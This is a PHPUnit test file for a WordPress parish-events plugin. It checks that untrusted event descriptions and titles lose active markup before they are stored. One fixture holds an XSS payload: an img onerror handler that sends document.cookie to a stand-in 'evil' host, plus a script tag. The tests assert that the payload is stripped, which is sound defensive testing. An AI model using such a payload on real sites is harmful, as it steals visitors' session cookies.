<?php

declare(strict_types=1);

namespace ADCT\ParishIntake\Publish {
    if (! function_exists(__NAMESPACE__ . '\wp_kses_post')) {
        /**
         * Stand-in for WordPress's allow-list filter: it drops everything but a few harmless tags. It exists so
         * the test proves PublicationContent routes untrusted text through the filter, not that kses is correct.
         */
        function wp_kses_post(string $text): string
        {
            return strip_tags($text, '<b><i><em><strong><p><br>');
        }
    }

    if (! function_exists(__NAMESPACE__ . '\wp_strip_all_tags')) {
        function wp_strip_all_tags(string $text): string
        {
            return trim(strip_tags($text));
        }
    }
}

namespace ADCT\ParishIntake\Tests\Unit\Publish {
    use ADCT\ParishIntake\Publish\PublicationContent;
    use DomainException;
    use PHPUnit\Framework\TestCase;

    /**
     * Event text is untrusted (email, feeds, RSS, portal) and WordPress only filters a post on save for a user
     * without `unfiltered_html`; an administrator or editor approving in wp-admin has it. PublicationStore writes
     * the post through PublicationContent so that markup never reaches post_content whoever approves.
     */
    final class PublicationContentTest extends TestCase
    {
        public function testActiveMarkupInADescriptionIsRemovedBeforeItIsStored(): void
        {
            $hostile = 'Mass at 9 <img src=x onerror="fetch(\'//evil/?c=\'+document.cookie)"> <script>alert(1)</script><b>all welcome</b>';

            $stored = PublicationContent::forPost($hostile, null);

            self::assertStringNotContainsString('<img', $stored);
            self::assertStringNotContainsString('<script', $stored);
            self::assertStringNotContainsString('onerror', strip_tags($stored));
            self::assertStringContainsString('<b>all welcome</b>', $stored);
            self::assertStringContainsString('Mass at 9', $stored);
        }

        public function testAnUpdateIsFilteredToo(): void
        {
            self::assertSame('xNew text', PublicationContent::forPost('<script>x</script>New text', 'Old text')); // tags gone, as kses leaves their text
        }

        public function testADescriptionTheEventAlreadyHoldsIsNotRewritten(): void
        {
            // A cancellation carries the live text through; an editor's own markup must not be stripped by it.
            $editorMarkup = '<iframe src="https://example.test/map"></iframe>Meet at the hall';

            self::assertSame($editorMarkup, PublicationContent::forPost($editorMarkup, $editorMarkup));
        }

        public function testPlainTextIsUnchanged(): void
        {
            self::assertSame("Line one\nLine two & more", PublicationContent::forPost("Line one\nLine two & more", null));
        }

        public function testATitleLosesMarkupButAnUnchangedTitleIsLeftAlone(): void
        {
            self::assertSame('Youth Massx', PublicationContent::title('Youth Mass<script>x</script>', null));
            self::assertSame('Youth Mass', PublicationContent::title('Youth Mass', 'Youth Mass'));
        }

        public function testATitleThatIsOnlyMarkupIsRefusedInsteadOfPublishedEmpty(): void
        {
            self::assertSame('0', PublicationContent::title('0', null));

            $this->expectException(DomainException::class);
            $this->expectExceptionMessage('needs a title');
            PublicationContent::title('<img alt="Retreat">', 'Live title');
        }
    }
}
